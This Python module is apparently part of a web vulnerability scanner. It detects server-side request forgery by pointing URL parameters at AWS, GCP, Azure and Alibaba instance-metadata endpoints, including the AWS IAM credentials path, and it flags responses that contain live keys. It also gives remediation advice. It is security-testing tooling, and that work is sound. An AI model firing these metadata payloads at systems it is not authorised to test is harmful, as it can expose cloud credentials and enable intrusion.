# ============================================================
# modules/ssrf_scanner.py — Server-Side Request Forgery (cloud metadata)
# Maps to: OWASP WSTG-INPV-19 / A10:2021 SSRF, CWE-918
# ============================================================
#
# Points URL-ish parameters at cloud instance-metadata endpoints and confirms
# via metadata CONTENT in the response (not a reflected URL). No OAST needed.
#
# Markers are response-only (never substrings of the canary URL) so an echoing
# app cannot false-positive. Concurrent probes; per-host request budget.
# ============================================================

from __future__ import annotations

import asyncio
import logging
import re
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from core.config import ScanConfig
from core.models import Vulnerability
from core.tool_runner import run_tool

log = logging.getLogger("redscanner")

_CVSS = {"critical": 9.1, "high": 8.6, "medium": 5.3}

_SSRF_PARAMS = {
    "url", "uri", "u", "link", "src", "source", "dest", "destination", "redirect",
    "redirect_uri", "return", "returnurl", "next", "continue", "data", "reference",
    "ref", "site", "path", "domain", "callback", "feed", "host", "port", "to",
    "out", "image", "imageurl", "img", "load", "file", "fetch", "proxy", "open",
    "show", "view", "remote", "target", "page", "webhook", "endpoint", "api",
}

_APPEND_PARAMS = ["url", "redirect", "dest", "uri"]

# markers must appear in the METADATA RESPONSE, never in the payload URL.
_METADATA_TARGETS = [
    {
        "cloud": "AWS",
        "url": "http://169.254.169.254/latest/meta-data/",
        "markers": r"\b(ami-id|instance-id|instance-type|local-hostname|public-keys|iam/security-credentials)\b",
    },
    {
        "cloud": "AWS-IAM",
        "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "markers": r"(AccessKeyId|SecretAccessKey|\"Token\"\s*:|:instance-profile/)",
    },
    {
        "cloud": "GCP",
        # Do NOT use 'computeMetadata' — it is a substring of the canary URL.
        "url": "http://metadata.google.internal/computeMetadata/v1/instance/",
        "markers": r"(Metadata-Flavor|Please add the `?Metadata-Flavor)",
    },
    {
        "cloud": "Azure",
        "url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "markers": r"(\"compute\"\s*:\s*\{|\"subscriptionId\"|\"vmId\"|\"resourceGroupName\")",
    },
    {
        "cloud": "Alibaba",
        "url": "http://100.100.100.200/latest/meta-data/",
        "markers": r"\b(instance-id|image-id|region-id|zone-id)\b",
    },
]

_CRED_RE = re.compile(r"(AccessKeyId|SecretAccessKey|\"Token\"\s*:)")
_MAX_CANDIDATES_PER_HOST = 12
_CONCURRENCY = 8
_MAX_FINDINGS_PER_HOST = 3


def _markers_safe(canary: str, pattern: str) -> bool:
    """Reject a marker pattern that would match the canary URL itself (echo FP)."""
    try:
        return not re.search(pattern, canary, re.IGNORECASE)
    except re.error:
        return False


# Drop any misconfigured target whose markers would match its own URL.
_METADATA_TARGETS = [t for t in _METADATA_TARGETS if _markers_safe(t["url"], t["markers"])]


class SSRFScanner:
    """Confirms cloud-metadata SSRF through URL-ish parameters."""

    def __init__(self, config: ScanConfig):
        self.config = config

    async def run(self, targets: list[str]) -> list[Vulnerability]:
        # Group candidates by host so budgets stay per-host.
        by_host: dict[str, list[tuple[str, str]]] = {}
        for target in targets:
            url = target if target.startswith("http") else f"http://{target}"
            host = urlparse(url).netloc.lower()
            bucket = by_host.setdefault(host, [])
            seen: set[str] = {f"{urlparse(u).path}|{p}" for u, p in bucket}
            for test_url, param in self._candidate_requests(url):
                key = f"{urlparse(test_url).path}|{param}"
                if key in seen:
                    continue
                seen.add(key)
                bucket.append((test_url, param))
                if len(bucket) >= _MAX_CANDIDATES_PER_HOST:
                    break

        sem = asyncio.Semaphore(_CONCURRENCY)
        vulns: list[Vulnerability] = []

        async def _probe_host(items: list[tuple[str, str]]) -> list[Vulnerability]:
            found: list[Vulnerability] = []
            for test_url, param in items:
                if len(found) >= _MAX_FINDINGS_PER_HOST:
                    break
                async with sem:
                    hit = await self._probe(test_url, param)
                if hit:
                    found.append(hit)
            return found

        batches = await asyncio.gather(
            *[_probe_host(items) for items in by_host.values()],
            return_exceptions=True,
        )
        for batch in batches:
            if isinstance(batch, Exception):
                log.debug("ssrf host error: %s", batch)
                continue
            vulns.extend(batch)

        log.info("SSRF scanner reported %s findings", len(vulns))
        return vulns

    def _candidate_requests(self, url: str):
        parsed = urlparse(url)
        existing = parse_qsl(parsed.query, keep_blank_values=True)
        existing_keys = {k.lower() for k, _ in existing}

        # Prefer params already on the URL (higher signal).
        for key, _ in existing:
            if key.lower() in _SSRF_PARAMS:
                yield url, key

        root = parsed._replace(fragment="")
        for param in _APPEND_PARAMS:
            if param not in existing_keys:
                merged = existing + [(param, "")]
                yield urlunparse(root._replace(query=urlencode(merged))), param

    async def _probe(self, base_url: str, param: str) -> Vulnerability | None:
        parsed = urlparse(base_url)
        pairs = parse_qsl(parsed.query, keep_blank_values=True)
        for target in _METADATA_TARGETS:
            marker_re = re.compile(target["markers"])
            new_pairs = [(k, target["url"] if k == param else v) for k, v in pairs]
            test_url = urlunparse(parsed._replace(query=urlencode(new_pairs)))
            status, body = await self._fetch(test_url)
            if not body:
                continue
            # Strip the canary URL before matching so a pure echo cannot fire.
            if _body_has_metadata_beyond_echo(body, target["url"], marker_re):
                return self._finding(base_url, param, target, status, body)
        return None

    def _finding(self, base_url: str, param: str, target: dict, status: int | None, body: str) -> Vulnerability:
        has_creds = bool(_CRED_RE.search(body))
        severity = "critical" if has_creds else "high"
        snippet = _first_match(re.compile(target["markers"]), body)
        return Vulnerability(
            vuln_type="ssrf_cloud_metadata",
            severity=severity,
            url=base_url,
            parameter=param,
            payload=f"{param}={target['url']}",
            description=(
                f"The '{param}' parameter is vulnerable to SSRF: setting it to the {target['cloud']} "
                f"instance-metadata endpoint returned metadata content in the response"
                + (", including live instance credentials" if has_creds else "")
                + ". An attacker can reach internal-only services and, on cloud hosts, steal the "
                "instance role's temporary credentials."
            ),
            remediation=(
                "Do not fetch user-supplied URLs server-side. If a fetch is required, enforce an "
                "allow-list of hosts, block link-local / RFC1918 ranges and the metadata IPs, and "
                "enable IMDSv2 (hop-limit 1, token-required) on AWS / equivalent controls on GCP/Azure."
            ),
            evidence=f"{param}={target['url']} → HTTP {status}; metadata marker '{snippet}' in body",
            tool="ssrf_scanner",
            cwe_id="CWE-918",
            cvss_score=_CVSS[severity],
        )

    async def _fetch(self, url: str) -> tuple[int | None, str]:
        t = min(self.config.timeout, 12)
        result = await run_tool(
            ["curl", "-s", "-i", "-A", "Mozilla/5.0", "--max-time", str(t), url],
            timeout=t + 5,
            quiet=True,
        )
        out = result.get("stdout") or ""
        if not out:
            return None, ""
        head, _, body = out.partition("\r\n\r\n")
        if not body and "\n\n" in out:
            head, _, body = out.partition("\n\n")
        status: int | None = None
        for line in head.splitlines():
            s = line.strip()
            if s.upper().startswith("HTTP/"):
                parts = s.split()
                if len(parts) >= 2 and parts[1].isdigit():
                    status = int(parts[1])
        return status, body


def _body_has_metadata_beyond_echo(body: str, canary: str, marker_re: re.Pattern) -> bool:
    """True when a marker match exists outside of a simple echo of the canary URL."""
    # Strip the canary string and re-check — if markers remain, it's real content.
    stripped = body.replace(canary, "")
    return bool(marker_re.search(stripped))


def _first_match(pattern: re.Pattern, body: str, width: int = 48) -> str:
    m = pattern.search(body)
    if not m:
        return ""
    text = m.group(0)
    return (text[:width] + "…") if len(text) > width else text
